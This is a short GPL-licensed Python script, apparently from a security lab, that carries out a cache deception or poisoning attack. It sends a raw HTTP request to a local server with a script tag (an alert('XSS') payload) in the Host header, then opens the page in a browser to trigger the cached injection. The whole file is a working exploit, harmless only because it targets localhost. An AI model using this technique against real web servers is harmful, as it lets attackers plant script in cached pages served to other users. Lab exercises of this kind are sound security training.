#!/usr/bin/env python3
# -*- coding: utf-8 -*-

###################
#    This file implements the cache deception exploit for the lab
#    Copyright (C) 2026  Maurice Lambert

#    This program is free software: you can redistribute it and/or modify
#    it under the terms of the GNU General Public License as published by
#    the Free Software Foundation, either version 3 of the License, or
#    (at your option) any later version.

#    This program is distributed in the hope that it will be useful,
#    but WITHOUT ANY WARRANTY; without even the implied warranty of
#    MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
#    GNU General Public License for more details.

#    You should have received a copy of the GNU General Public License
#    along with this program.  If not, see <https://www.gnu.org/licenses/>.
##################

from socket import socket
s = socket()
s.connect(("127.0.0.1", 8080))
s.sendall(b'GET / HTTP/1.0\r\nHost: <script>alert("XSS")</script>\r\n\r\n')
s.recv(4096)
s.close()

from webbrowser import open
open("http://127.0.0.1:8080/")